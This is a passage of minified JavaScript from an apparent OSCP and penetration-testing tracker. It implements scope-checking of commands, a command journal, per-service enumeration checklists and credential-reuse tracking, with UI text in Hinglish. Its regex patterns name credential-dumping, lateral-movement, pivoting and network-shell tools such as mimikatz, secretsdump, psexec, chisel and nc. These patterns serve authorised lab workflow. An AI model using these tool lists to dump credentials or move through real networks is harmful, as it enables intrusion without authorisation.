async function guardedCopyText(text,label='Command',inlineEl=null,opts={}){text=String(text||'');const base=lintCommand(text);let issues=base.issues.map(i=>({...i}));if(opts.allowPlaceholders){issues=issues.map(i=>i.code==='placeholder'?{...i,sev:'warn',title:'Template placeholder(s) bache hain',why:i.why+' Execution se pehle unhe edit/replace karo.'}:i)}const result={...base,issues};if(inlineEl)inlineEl.innerHTML=guardIssuesHTML(result);const statusEl=opts.statusEl||null;const report=(ok,okText,failText)=>{if(statusEl)setCopyStatus(statusEl,ok,okText,failText)};const blockers=issues.filter(i=>i.sev==='block');if(blockers.length){toast(`${label} copy blocked — ${blockers.map(i=>i.title).join(' · ')}`);report(false,'',`${label} copy blocked — ${blockers.map(i=>i.title).join(' · ')}`);return false}const warnings=issues.filter(i=>i.sev==='warn');if(warnings.length){const ok=confirm('Guard warning(s):\n\n'+warnings.map(i=>'• '+i.title+': '+i.why).join('\n')+'\n\nPhir bhi copy karun?');if(!ok){toast(`${label} copy cancel ho gaya — guard warnings review karo`);report(false,'',`${label} copy cancel ho gaya — guard warnings review karo`);return false}}const ok=await copyText(text);toast(ok?`${label} guard ke baad copy ho gaya`:`${label} copy browser ne block kiya`);report(ok,`${label} guard ke baad copy ho gaya`,`${label} copy browser ne block kiya`);return ok}
function renderGuard(){if(!$('#scopeEntries'))return;$('#scopeEntries').value=normalizedScope().join('\n');$('#guardRequireScope').checked=guardConfig.requireScope!==false;$('#guardPlaceholder').checked=guardConfig.checkPlaceholders!==false;$('#guardLhost').value=guardConfig.lhost||'';$('#scopeEntries').defaultValue=$('#scopeEntries').value;$('#guardLhost').defaultValue=$('#guardLhost').value;const s=$('#guardMsfTarget');s.innerHTML='<option value="">Select nahi kiya — restricted Metasploit use nahi kar raha</option>'+targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');s.value=guardConfig.msfTargetId||'';const e=normalizedScope();$('#scopeResolved').innerHTML=e.length?e.map(x=>`<span class="scopePill">${esc(x)}</span>`).join(''):'Scope configure nahi hai.';}
function saveGuard(){const lh=$('#guardLhost').value.trim();if(lh&&!parseIPv4(lh)){alert('LHOST valid IPv4 address hona chahiye (jaise 10.10.14.5). Guard save nahi hua.');return}guardConfig={entries:$('#scopeEntries').value.split(/[\s,;]+/).map(x=>x.trim()).filter(Boolean),requireScope:$('#guardRequireScope').checked,checkPlaceholders:$('#guardPlaceholder').checked,lhost:lh,msfTargetId:$('#guardMsfTarget').value};safeStoreSet(STORE+'guardConfig',JSON.stringify(guardConfig));v9Dirty=true;renderGuard();toast('Guard save ho gaya — '+guardConfig.entries.length+' scope entries')}$('#saveGuardConfig').onclick=saveGuard;$('#scopeFromTargets').onclick=()=>{const set=new Set([...normalizedScope(),...targets.map(t=>normalizeScopeEntry(t.ip)).filter(Boolean)]);$('#scopeEntries').value=[...set].join('\n');saveGuard()};$('#lintGuardCommand').onclick=()=>{$('#guardResults').innerHTML=guardIssuesHTML(lintCommand($('#guardCommand').value))};

function inferJournalCategory(cmd){const l=cmd.toLowerCase();if(/\bnmap\b|ferox|ffuf|gobuster|whatweb|nikto|ldapsearch/.test(l))return'enum';if(/\bssh\b|evil-winrm|psexec|wmiexec|atexec|smbexec|mssqlclient/.test(l))return'access';if(/sudo\s+-l|find .*perm|winpeas|linpeas|whoami\s+\/priv|getcap|systemctl|schtasks/.test(l))return'privesc-enum';if(/ligolo|chisel|proxychains|ssh\s+-[ldr]|socat/.test(l))return'pivot';if(/local\.txt|proof\.txt|ipconfig|ip addr|ifconfig/.test(l))return'evidence';if(/hashcat|john|secretsdump|mimikatz/.test(l))return'credential';return'other'}
function cleanPromptCommand(line,mode='auto'){let s=line.replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g,'').trimEnd(),m;m=s.match(/^(?:PS\s+[^>]+>|[A-Za-z]:\\[^>]*>)\s*(.+)$/);if(m)return m[1].trim();m=s.match(/^(?:└─[$#]|[$#])\s*(.+)$/);if(m)return m[1].trim();m=s.match(/^[\w.@-]+(?::[^\n$#]+)?[$#]\s+(.+)$/);if(m)return m[1].trim();m=s.match(/^\s*\d+\s+(.+)$/);if((mode==='history'||mode==='auto')&&m)return m[1].trim();m=s.match(/^\s*\d{9,}:\d+;(.+)$/);if((mode==='history'||mode==='auto')&&m)return m[1].trim();return null}
function parseJournalText(text,mode='auto'){text=String(text??'');if(text.length>MAX_TEXT_INTAKE_CHARS)throw new Error('Journal input 10 MB text safety limit se zyada hai');const out=[],seen=new Set();for(const line of text.split(/\r?\n/)){const cmd=cleanPromptCommand(line,mode);if(!cmd||cmd.length<2||seen.has(cmd))continue;if(/^(?:Nmap scan report|Starting Nmap|PORT\s+STATE|uid=\d+|Windows IP Configuration)/i.test(cmd))continue;seen.add(cmd);const g=lintCommand(cmd);out.push({id:Date.now()+'-'+Math.random(),command:cmd,category:inferJournalCategory(cmd),selected:true,guard:g.issues.map(x=>x.sev),source:'transcript'})}return out.slice(0,1000)}
function renderJournalSelectors(){const s=$('#journalTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}
function renderJournalPreview(){const root=$('#journalPreview');if(!root)return;const b=journalPreview.filter(x=>x.guard.includes('block')).length,w=journalPreview.filter(x=>x.guard.includes('warn')).length;$('#journalPreviewStats').innerHTML=`<div class="tiny">Preview — apply karne tak save nahi hoga</div><div class="journalStat"><b>${journalPreview.length}</b><br><span class="tiny">commands</span></div><div class="journalStat"><b>${b}</b><br><span class="tiny">guard block</span></div><div class="journalStat"><b>${w}</b><br><span class="tiny">guard warning</span></div>`;$('#applyJournalPreview').disabled=!journalPreview.some(x=>x.selected);root.innerHTML=journalPreview.length?journalPreview.map((j,i)=>`<div class="journalRow"><input class="journalSelect" data-ji="${i}" type="checkbox" ${j.selected?'checked':''}><span class="chip">${esc(j.category)}</span><div class="journalCmd">${esc(j.command)}</div><span class="guardStatus ${j.guard.includes('block')?'bad':j.guard.includes('warn')?'warn':'ok'}">${j.guard.includes('block')?'BLOCK':j.guard.includes('warn')?'WARN':'OK'}</span></div>`).join(''):'Kuch parse nahi hua.';$$('.journalSelect').forEach(x=>x.onchange=()=>{journalPreview[+x.dataset.ji].selected=x.checked;renderJournalPreview()})}
function renderJournal(){const t=activeTarget(),body=$('#journalBody');if(!body||!t)return;$('#journalTarget').value=t.id;const q=($('#journalFilter').value||'').toLowerCase(),items=(t.journal||[]).filter(j=>!q||j.command.toLowerCase().includes(q)||j.category.toLowerCase().includes(q)||String(j.note||'').toLowerCase().includes(q));body.innerHTML=items.length?items.map(j=>{const g=lintCommand(j.command),sev=g.issues.some(x=>x.sev==='block')?'BLOCK':g.issues.some(x=>x.sev==='warn')?'WARN':'OK';return`<tr><td>${new Date(j.at).toLocaleString()}</td><td><select class="journalCatEdit" data-jid="${esc(j.id)}">${['enum','access','credential','privesc-enum','pivot','evidence','other'].map(c=>`<option ${c===j.category?'selected':''}>${c}</option>`).join('')}</select></td><td class="journalCmd">${esc(j.command)}</td><td><span class="guardStatus ${sev==='BLOCK'?'bad':sev==='WARN'?'warn':'ok'}">${sev}</span></td><td><input class="journalReport" data-jid="${esc(j.id)}" type="checkbox" ${j.includeReport!==false?'checked':''}></td><td><input class="journalNoteEdit" data-jid="${esc(j.id)}" value="${esc(j.note||'')}" placeholder="note"></td><td><button class="btn bad journalDel" data-jid="${esc(j.id)}">×</button></td></tr>`}).join(''):'<tr><td colspan="7" class="muted">Is target journal me koi command nahi hai.</td></tr>';$$('.journalCatEdit').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.category=x.value;saveTargets();renderJournal()});$$('.journalReport').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.includeReport=x.checked;saveTargets();renderReportJournalSummary()});$$('.journalNoteEdit').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.note=x.value;saveTargets()});$$('.journalDel').forEach(x=>x.onclick=()=>{t.journal=t.journal.filter(y=>y.id!==x.dataset.jid);saveTargets();renderJournal();renderReportJournalSummary()})}
async function readJournalFiles(files){for(const f of files){try{assertImportFileSize(f,'Journal input');journalPreview.push(...parseJournalText(await f.text(),$('#journalParser').value));if(journalPreview.length>3000){journalPreview=journalPreview.slice(0,3000);toast('Browser slow na ho, isliye journal preview me zyada se zyada 3000 commands dikhte hain')}}catch(e){toast(`Parse nahi ho saka: ${f.name}`)}}renderJournalPreview()}$('#journalFiles').onchange=e=>readJournalFiles([...e.target.files]);$('#parseJournalPaste').onclick=()=>{journalPreview=parseJournalText($('#journalPaste').value,$('#journalParser').value);renderJournalPreview()};$('#clearJournalPreview').onclick=()=>{journalPreview=[];$('#journalPaste').value='';renderJournalPreview()};$('#applyJournalPreview').onclick=()=>{const t=targets.find(x=>x.id===$('#journalTarget').value)||activeTarget();if(!t)return;const existing=new Set((t.journal||[]).map(x=>x.command));let n=0;journalPreview.filter(x=>x.selected).forEach(x=>{if(existing.has(x.command))return;t.journal.push({id:crypto.randomUUID?crypto.randomUUID():x.id,at:Date.now(),command:x.command,category:x.category,note:'',includeReport:true,source:x.source});existing.add(x.command);n++});if(n){logEvent(t,'journal',`${n} unique commands journal me import hue`);saveTargets()}renderJournal();renderReportJournalSummary();toast(`${n} command(s) add hue`)};$('#journalTarget').onchange=e=>{setActiveTarget(e.target.value);renderJournal()};$('#journalFilter').oninput=renderJournal;$('#copyJournalCommands').onclick=async()=>{const t=activeTarget();await guardedCopyText((t?.journal||[]).map(x=>x.command).join('\n'),'Journal commands',null,{statusEl:$('#copyJournalCommands')})};
function journalMarkdown(t){const items=(t?.journal||[]).filter(x=>x.includeReport!==false);return items.length?`## Command Journal\n\n${items.map((j,i)=>`${i+1}. **${j.category}**\n\n\`\`\`bash\n${j.command}\n\`\`\`${j.note?`\n\nNote: ${j.note}`:''}`).join('\n\n')}\n`:''}$('#exportJournal').onclick=()=>{const t=activeTarget();if(t)downloadText(`OSCP-${safeName(t)}-command-journal.md`,journalMarkdown(t),'text/markdown')};function renderReportJournalSummary(){const root=$('#reportJournalSummary'),t=activeTarget();if(!root||!t)return;const items=(t.journal||[]).filter(x=>x.includeReport!==false);root.innerHTML=items.length?`<b>${items.length}</b> command(s) generated report me append honge.<div class="tiny">Inclusion Command Journal me manage karo.</div>`:'Report ke liye koi journal command select nahi hai.'}
const v10ReportMarkdownBase=reportMarkdown;reportMarkdown=function(t){return v10ReportMarkdownBase(t)+(t?.journal?.some(x=>x.includeReport!==false)?'\n\n'+journalMarkdown(t):'')};const v10RenderReportBase=renderReport;renderReport=function(){v10RenderReportBase();renderReportJournalSummary()};
const v10SessionPayloadBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v10SessionPayloadBase(includeSecrets);o.app='OSCP-V10';o.version=10;o.guardConfig=guardConfig;return o};const v10RestoreBase=restoreV9Payload;restoreV9Payload=function(o){guardConfig=o?.guardConfig?normalizeGuardConfig(o.guardConfig):normalizeGuardConfig({});v10RestoreBase(o);guardConfig=normalizeGuardConfig(guardConfig);safeStoreSet(STORE+'guardConfig',JSON.stringify(guardConfig));renderGuard();renderAllV10()};
function journalCount(){return targets.reduce((n,t)=>n+(t.journal?.length||0),0)}const v10HealthBase=renderSessionHealth;renderSessionHealth=function(){v10HealthBase();const root=$('#sessionHealth');if(root)root.innerHTML+=`<div class="healthBox"><div class="healthNum">${journalCount()}</div><div class="tiny">journal commands</div></div><div class="healthBox"><div class="healthNum">${normalizedScope().length}</div><div class="tiny">scope entries</div></div>`};
function renderAllV10(){renderAllV9();renderGuard();renderJournalSelectors();renderJournalPreview();renderJournal();renderReportJournalSummary();}const v10Switch=switchView;switchView=function(id){v10Switch(id);if(id==='guardView')renderGuard();if(id==='journalView'){renderJournalSelectors();renderJournal();renderJournalPreview()}};

/* ===== V11 Expert Operator / Coverage / Credential Debt ===== */
window.__OSCP_CORE_STAGE__='v11';
let expertPrefs=safeStoredRecord(STORE+'expertPrefs',{rotation:30,break:120});expertPrefs={...expertPrefs,rotation:Number.isFinite(+expertPrefs.rotation)?Math.min(240,Math.max(5,Math.round(+expertPrefs.rotation))):30,break:Number.isFinite(+expertPrefs.break)?Math.min(360,Math.max(15,Math.round(+expertPrefs.break))):120};
const SERVICE_PLAYBOOKS={
 FTP:{ports:[21],tag:'[PORT:21]',checks:[['banner','Banner/version capture karo',/ftp|21\/tcp/i],['anon','Anonymous/login path try karo',/ftp.*anonymous|anonymous.*ftp|ftp\s+.*@/i],['list','Recursively list karo / files inspect karo',/ftp.*ls|ftp.*dir|wget.*ftp:|curl.*ftp:/i],['write','Writable upload tabhi check karo jab sahi lage',/ftp.*put\s|ftp.*upload/i]]},
 SSH:{ports:[22],tag:'[PORT:22]',checks:[['banner','Exact SSH/version capture karo',/nmap.*22|ssh-keyscan|ssh\s+-v/i],['cred','Mile hue credentials/keys test karo',/^ssh\s|sshpass| -i\s+.*ssh|ssh\s+.*@/i],['keys','Shell ke baad keys/config inspect karo',/\.ssh|authorized_keys|id_rsa|id_ed25519/i]]},
 SMTP:{ports:[25,465,587],tag:'[PORT:25]',checks:[['banner','Banner/capabilities capture karo',/smtp|ehlo|helo/i],['users','User enumeration exposed hai ya nahi, check karo',/vrfy|expn/i],['relay','Relay tabhi validate karo jab relevant/safe ho',/rcpt to:|mail from:/i]]},
 POP3:{ports:[110,995],tag:'[PORT:110]',checks:[['banner','POP3 banner/capabilities capture karo',/pop3|\bCAPA\b|openssl\s+s_client[^\n]*995/i],['auth','Sirf justified/recovered credential validate karo',/\bUSER\s+[^\n]+\bPASS\b|curl[^\n]*pop3/i],['mail','Auth ke baad sirf objective ke kaam ke messages inspect karo',/\bLIST\b|\bRETR\s+\d+/i]]},
 IMAP:{ports:[143,993],tag:'[PORT:143]',checks:[['banner','IMAP banner/capabilities capture karo',/imap|CAPABILITY|openssl\s+s_client[^\n]*993/i],['auth','Sirf justified/recovered credential validate karo',/\bLOGIN\b|curl[^\n]*imap/i],['mail','Auth ke baad useful mailboxes/messages inspect karo',/\bSELECT\b|\bFETCH\b|\bLIST\b[^\n]*mail/i]]},
 DNS:{ports:[53],tag:'[PORT:53]',checks:[['records','Records/SRV query karo',/\bdig\b|nslookup|host\s+/i],['axfr','Known zone par AXFR try karo',/axfr/i],['hosts','Mile hue hostnames vhost/hosts mapping me daalo',/\/etc\/hosts|resolve|vhost|ffuf.*host:/i]]},
 WEB:{ports:[80,443,8000,8080,8443,8888],tag:'[WEB:ENUM]',checks:[['host','Hostname/vhost/TLS names confirm karo',/whatweb|curl.*-i|openssl s_client|ffuf.*host:/i],['source','Source/robots/sitemap inspect karo',/robots\.txt|sitemap|view-source|curl.*robots/i],['content','Content discovery karo',/ferox|gobuster|ffuf.*-u|dirsearch/i],['auth','Authentication/default creds/session inspect karo',/login|signin|burp|cookie/i],['params','Parameters/API/manual functionality test karo',/burp|curl.*[?&]|api|postman/i],['backup','Backups/config/source exposure dhoondho',/\.bak|\.old|backup|\.git|\.env|config/i]]},
 SMB:{ports:[139,445],tag:'[PORT:445]',checks:[['guest','Null/guest/basic access try karo',/smbclient.*-n|smbclient.*-l|nxc smb.*-u ['\"]{0,1}['\"]|guest/i],['shares','Shares enumerate karo',/--shares|smbclient\s+-l|smbmap/i],['users','Relevant ho to users/RPC check karo',/rpcclient|--users|enum4linux/i],['files','Accessible files inspect karo',/smbclient.*-c|recurse|prompt off|get\s+/i],['creds','Mile hue credentials test karo',/nxc smb.*-u|smbclient.*-u/i]]},
 LDAP:{ports:[389,636,3268,3269],tag:'[AD:LDAP]',checks:[['base','Naming context/domain pata karo',/ldapsearch.*namingcontexts|rootdse/i],['objects','Users/groups/computers enumerate karo',/ldapsearch.*objectclass|bloodhound-ce-python|sharphound/i]]},
 KERBEROS:{ports:[88],tag:'[AD:KERBEROS]',checks:[['time','Kerberos debugging se pehle DNS/DC/time confirm karo',/\bdate\b|ntpdate|timedatectl|rdate/i],['users','Domain users ki list banao / validate karo',/kerbrute|GetNPUsers|ldapsearch.*samaccountname/i],['asrep','AS-REP candidates check karo',/GetNPUsers/i],['spn','Creds milne ke baad SPNs check karo',/GetUserSPNs/i]]},
 RPCBIND:{ports:[111],tag:'[PORT:111]',checks:[['rpc','Registered RPC programs enumerate karo',/rpcinfo\s+-p|nmap[^\n]*rpcinfo/i],['map','Mile hue RPC programs ko asli service/port se map karo',/rpcinfo|program version protocol port/i]]},
 MSRPC:{ports:[135],tag:'[PORT:135]',checks:[['epm','RPC endpoint mapper enumerate karo',/impacket-rpcdump|rpcdump\.py|nmap[^\n]*msrpc-enum/i],['map','Interesting UUIDs/endpoints ko concrete service ya agli hypothesis se map karo',/rpcdump|msrpc-enum|endpoint mapper|\buuid\b/i]]},
 NFS:{ports:[2049],tag:'[LINUX:NFS]',checks:[['rpc','Rpcbind exposed ho to RPC map me NFS/mountd confirm karo',/rpcinfo.*(?:nfs|mountd)|(?:nfs|mountd).*rpcinfo/i],['exports','Exports list karo',/showmount/i],['mount','Mount karke permissions inspect karo',/mount.*nfs|mount -t nfs/i]]},
 SNMP:{ports:[161],tag:'[PORT:161]',checks:[['community','Known/default community manually test karo',/snmpwalk|snmpget/i],['intel','Users/processes/software/routes enumerate karo',/snmpwalk/i]]},
 MSSQL:{ports:[1433],tag:'[PORT:1433]',checks:[['auth','Credentials validate karo',/nxc mssql|mssqlclient/i],['context','DB/login/impersonation context enumerate karo',/mssqlclient|select.*system_user|execute as|impersonat/i],['links','Linked-server/context tabhi check karo jab mile',/sp_linkedservers|openquery|linked server/i]]},
 ORACLE:{ports:[1521],tag:'[PORT:1521]',checks:[['listener','Listener/version/status capture karo',/oracle-tns-version|tnscmd10g.*(?:version|status)|1521\/tcp/i],['service','Evidence ya ek focused discovery path se SID/service name pehchano',/odat(?:\.py)?\s+sidguesser|oracle-sid-brute|service_name|sid=/i],['auth','Ek justified credential validate karo, bina inline password dikhaye',/sqlplus\s+-L|sqlplus\s+[^\n]*@/i],['context','Auth ke baad, module chunne se pehle DB user/roles/version record karo',/session_roles|v\$version|select\s+user|current_user/i]]},
 MYSQL:{ports:[3306],tag:'[PORT:3306]',checks:[['auth','Credentials validate karo',/mysql\s+-h|nxc.*mysql/i],['data','Databases/config secrets enumerate karo',/show databases|information_schema|mysql.*-e/i]]},
 RDP:{ports:[3389],tag:'[PORT:3389]',checks:[['auth','Mile hue credentials validate karo',/nxc rdp|xfreerdp|rdesktop/i]]},
 WINRM:{ports:[5985,5986],tag:'[PORT:5985]',checks:[['auth','Credentials validate karo',/nxc winrm|evil-winrm/i],['shell','Authorization ho to stable shell lo aur phir se enumerate karo',/evil-winrm/i]]},
 REDIS:{ports:[6379],tag:'[PORT:6379]',checks:[['auth','Auth/config/data exposure check karo',/redis-cli/i]]},
 DOCKER:{ports:[2375,2376],tag:'[PORT:2375]',checks:[['version','Docker API/version aur TLS/auth requirement confirm karo',/docker[^\n]*version|curl[^\n]*(?:2375|2376)[^\n]*\/version/i],['inventory','Containers/images tabhi enumerate karo jab API access confirm ho',/docker[^\n]*\bps\b|containers\/json|docker[^\n]*images/i],['control','Kisi bhi host-impacting action se pehle daemon context aur exact control primitive confirm karo',/docker[^\n]*\binfo\b|docker[^\n]*inspect/i]]},
 ELASTICSEARCH:{ports:[9200],tag:'[PORT:9200]',checks:[['version','Elasticsearch version/cluster identity capture karo',/curl[^\n]*9200[^\n]*\/?(?:\s|$)|elasticsearch/i],['indices','Data query karne se pehle indices/aliases list karo',/_cat\/indices|_aliases/i],['data','Sirf specific useful index/document query karo',/_search|_doc\//i]]},
 MONGODB:{ports:[27017],tag:'[PORT:27017]',checks:[['auth','Auth check karo aur databases/collections enumerate karo',/mongosh|mongo\s+--host/i]]},
 POSTGRES:{ports:[5432],tag:'[PORT:5432]',checks:[['banner','PostgreSQL/version/TLS confirm karo',/nmap.*5432|postgres|pgsql/i],['auth','Discovered/default credentials tabhi validate karo jab justified ho',/psql\s|PGPASSWORD/i],['data','Auth ke baad databases/roles/config enumerate karo',/\\l|pg_database|pg_roles|show all/i]]},
 VNC:{ports:[5900],tag:'[PORT:5900]',checks:[['banner','VNC/security type confirm karo',/vnc-info|vncviewer|5900\/tcp/i],['auth','Sirf justified/default/recovered credentials validate karo',/vncviewer|hydra.*vnc|medusa.*vnc/i]]},
 TELNET:{ports:[23],tag:'[PORT:23]',checks:[['banner','Telnet banner/login behavior capture karo',/telnet|23\/tcp/i],['auth','Sirf justified/recovered credentials try karo',/^telnet\s|hydra.*telnet/i]]},
 RSYNC:{ports:[873],tag:'[PORT:873]',checks:[['modules','Exposed rsync modules list karo',/rsync.*::|873\/tcp/i],['files','Sirf useful module content inspect karo',/rsync.*::/i]]}
};
function genericServicePlaybook(p){
 const port=+p?.port||0,proto=String(p?.proto||'tcp').replace(/[^a-z]/gi,'')||'tcp',portEsc=String(port).replace(/[.*+?^${}()|[\]\\]/g,'\\$&');
 const fingerprint=new RegExp(String.raw`(?:nmap[^\n]*(?:-p(?:ort)?\s*${portEsc}\b)|\b${portEsc}/${proto}\b)`,'i');
 const manual=new RegExp(String.raw`(?:nc|ncat|telnet|curl|openssl\s+s_client|socat)[^\n]*(?:[:\s])${portEsc}\b`,'i');
 return{tag:'[SERVICE:UNKNOWN]',checks:[
  ['fingerprint','Exact port/service/version capture karo',fingerprint],
  ['manual','Is exact protocol/application se manually interact karo',manual],
  ['hypothesis','Evidence ke basis par agla test tay karo; exact-version exploit sirf prerequisites poore hone ke baad',/(?!)/]
 ]}
}

function upgradeV11Target(t){t=upgradeV10Target(t);t.coverage=plainRecord(t.coverage)?t.coverage:{};for(const k of Object.keys(t.coverage)){if(!plainRecord(t.coverage[k]))delete t.coverage[k]}t.firstTouched=Number.isFinite(+t.firstTouched)?+t.firstTouched:(+t.updated||Date.now());return t}
targets=targets.map(upgradeV11Target);
const v11NewTargetBase=newTarget;newTarget=function(){return upgradeV11Target(v11NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v10 → v11 legacy migration block was deleted —
   state-migration.js runs first and already migrates v10 state to v16.
   Note: this block was the only unguarded one — it overwrote live targets
   whenever a v10 key still existed, which state-migration.js now prevents
   by removing the v10 keys at boot. */

function journalText(t){return (t?.journal||[]).map(j=>j.command).join('\n')}
function serviceInstances(t){
 const ports=(t?.ports||[]).filter(p=>p.state!=='closed'),groups=new Map(),unknown=[];
 for(const p of ports){const name=canonicalServiceName(p);if(name&&SERVICE_PLAYBOOKS[name]){if(!groups.has(name))groups.set(name,[]);groups.get(name).push(p)}else unknown.push(p)}
 const out=[...groups.entries()].map(([name,ps])=>[name,SERVICE_PLAYBOOKS[name],ps]);
 for(const p of unknown){const label=`UNKNOWN ${p.port}/${p.proto||'tcp'}${p.service?' · '+p.service:''}`;out.push([label,genericServicePlaybook(p),[p]])}
 return out;
}
function checkCoverage(t,name,pb){
 const jt=journalText(t),manual=t.coverage?.[name]||{},rows=pb.checks.map(([id,label,re])=>{const auto=re.test(jt),done=auto||manual[id]===true;return{id,label,auto,done}});return rows;
}
function coverageStats(t){let done=0,total=0;for(const [n,pb] of serviceInstances(t)){for(const r of checkCoverage(t,n,pb)){total++;if(r.done)done++}}return{done,total,pct:total?Math.round(done/total*100):0}}
function uncoveredServices(t){const out=[];for(const [n,pb,ports] of serviceInstances(t)){const rows=checkCoverage(t,n,pb),missing=rows.filter(x=>!x.done);if(missing.length)out.push({name:n,pb,ports,missing})}return out}

function closureItems(t){
 const items=[];const add=(k,l,ok)=>items.push({k,l,ok:!!ok});
 if(t.status.foothold||t.status.local||t.status.privesc||t.status.proof){add('localRead','local.txt original location se padha',t.evidence?.localRead);add('localSubmitted','local flag submit kiya',t.evidence?.localSubmitted);add('localScreenshot','local screenshot me proof + IP dikh raha hai',t.evidence?.localScreenshot);add('footholdRecorded','foothold + exact commands record kiye',t.evidence?.footholdRecorded&&t.evidence?.commandsRecorded)}
 if(t.status.privesc||t.status.proof){add('proofRead','proof.txt original location se padha',t.evidence?.proofRead);add('proofSubmitted','proof flag submit kiya',t.evidence?.proofSubmitted);add('proofScreenshot','proof screenshot me proof + IP dikh raha hai',t.evidence?.proofScreenshot);add('privescRecorded','privesc path reproducible hai',t.evidence?.privescRecorded&&t.evidence?.reproducible)}
 return items;
}
function credentialDebts(){
 const debts=[];for(const c of credentials){const scope=String(c.scope||'domain').toLowerCase();for(const t of targets){const svc=[...new Set((t.ports||[]).filter(p=>p.state!=='closed').map(canonicalServiceName).filter(s=>['SMB','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','WEB'].includes(s)))];
   const relevant=svc.filter(s=>scope==='application'?s==='WEB':scope==='local'?!['LDAP','KERBEROS'].includes(s):true);
   for(const s of relevant){const st=c.checks?.[t.id+'|'+s]||'untested';if(st!=='untested'&&st!=='inconclusive')continue;let p=3,why=st==='inconclusive'?'Credential test ka result saaf nahi tha — is par bharosa karne se pehle phir test karo.':'Credential relevant exposed service par abhi test nahi hua hai.';
    if(scope==='application'){if(c.sourceTarget&&c.sourceTarget!==t.id)continue;p=2;why='Application-scoped credential: jis web app se mila hai, sirf usi par test karo, jab tak reuse ka alag evidence na ho.'}
    else if(scope==='local'){const sameHost=!c.sourceTarget||c.sourceTarget===t.id;if(!sameHost){p=4;why='Dusre host par local credential sirf reuse hypothesis hai; ise domain-wide identity mat samjho.'}else{if(s==='SMB'||s==='WINRM'||s==='SSH')p=1;else if(s==='MSSQL'||s==='RDP')p=2;why='Local credential: local-auth semantics se validate karo; ise LDAP/Kerberos par mat bhejo.'}}
    else{if(s==='WINRM'||s==='SSH'||s==='SMB'||s==='LDAP'||s==='KERBEROS')p=1;else if(s==='MSSQL'||s==='RDP')p=2;why='Domain credential: sahi domain identity use karke relevant domain/member services par validate karo.'}
    debts.push({p,c,t,s,why})
   }
  }}
 return debts.sort((a,b)=>a.p-b.p);
}
function attentionQueue(t){
 const q=[],add=(p,title,why,tag,kind='action')=>q.push({p,title,why,tag,kind});
 if(!t)return[];
 const closure=closureItems(t).filter(x=>!x.ok);if((t.status.foothold||t.status.privesc)&&closure.length)add(0,'SABSE PEHLE POINTS BANK KARO',closure.slice(0,4).map(x=>x.l).join(' · '),'[EVIDENCE:PACKET]','evidence');
 const debts=credentialDebts().filter(d=>d.t.id===t.id).slice(0,4);for(const d of debts)add(d.p,`${d.c.user} ko test karo — target: ${d.s}`,`Untested credential × exposed service, target: ${targetLabel(t)}.`,'[CREDS:FANOUT]','credential');
 for(const f of (t.findings||[]).filter(f=>['high','prereq'].includes(f.confidence)).slice(0,5))add(f.confidence==='high'?1:2,`Validate karo: ${f.title}`,`Current confidence: ${confLabel(f.confidence)}. Prerequisite/trigger prove karo, ya hypothesis chhod do.`,f.tag||'[EXPLOIT:GATE]','finding');
 for(const u of uncoveredServices(t).slice(0,5))add(2,`${u.name}: ${u.missing[0].label}`,`${u.missing.length} minimum-enumeration checks abhi bhi baki hain — target: ${u.ports.map(p=>p.port+'/'+p.proto).join(', ')}.`,u.pb.tag,'coverage');
 const recs=recommendActions(t);for(const r of recs.slice(0,3))add(Math.min(4,r.p+1),r.title,r.why,r.tag,'methodology');
 const seen=new Set();return q.sort((a,b)=>a.p-b.p).filter(x=>{const k=x.title+'|'+x.tag;if(seen.has(k))return false;seen.add(k);return true}).slice(0,12)
}
function phaseFor(t){if(!t)return'enumeration';if(t.stage==='complete')return'closure';if(t.status.privesc||t.status.proof)return'evidence';if(t.status.foothold||hasSignal(t,'linux-shell')||hasSignal(t,'windows-shell'))return'privesc';if((t.findings||[]).some(f=>['high','prereq'].includes(f.confidence))||hasSignal(t,'creds'))return'validation';return'enumeration'}


function renderDebt(){
 const debts=credentialDebts(),body=$('#debtBody'),stats=$('#debtStats');if(!body)return;stats.innerHTML=`<div class="journalStat"><b>${debts.length}</b><br><span class="tiny">untested combinations</span></div><div class="journalStat"><b>${debts.filter(d=>d.p===1).length}</b><br><span class="tiny">high priority</span></div><div class="journalStat"><b>${new Set(debts.map(d=>d.c.id)).size}</b><br><span class="tiny">debt wale credentials</span></div>`;
 body.innerHTML=debts.length?debts.map(d=>`<tr><td class="${d.p===1?'debtHigh':'debtWarn'}">P${d.p} — ${d.p===1?'High':d.p===2?'Medium':d.p===3?'Lower':'Sabse kam'}</td><td><b>${esc(d.c.user)}</b><div class="tiny">${esc(d.c.type)} · ${esc(d.c.scope)}</div></td><td>${esc(targetLabel(d.t))}</td><td>${esc(d.s)}</td><td>${esc(d.why)}</td><td><div class="row">${V8_CMD_SERVICES.includes(d.s)?`<button class="btn debtBuild" data-tid="${esc(d.t.id)}" data-cid="${esc(d.c.id)}" data-svc="${esc(d.s)}">Banao</button>`:''}<button class="btn debtGo" data-tid="${esc(d.t.id)}">Matrix</button></div></td></tr>`).join(''):'<tr><td colspan="6" class="muted">Koi relevant untested credential/service combination nahi mila.</td></tr>';$$('.debtBuild').forEach(b=>b.onclick=()=>openCommandBuilderFor(b.dataset.tid,b.dataset.cid,b.dataset.svc));$$('.debtGo').forEach(b=>b.onclick=()=>{setActiveTarget(b.dataset.tid);switchView('credentialsView');renderCredentialMatrix()});
}
$('#debtOpenMatrix').onclick=()=>switchView('credentialsView');

function workspaceExpertHTML(t){const st=coverageStats(t),q=attentionQueue(t),closure=closureItems(t);return`<div class="row" style="justify-content:space-between"><div><b>Coverage ${st.pct}%</b> · ${q.length} attention item(s) · ${credentialDebts().filter(d=>d.t.id===t.id).length} credential debt</div><button class="btn" id="wsOpenExpert">Expert Operator →</button></div><div class="tiny" style="margin-top:6px">${closure.some(x=>!x.ok)?'Closure/evidence adhoori hai.':'Abhi koi closure blocker active nahi hai.'}</div>`}
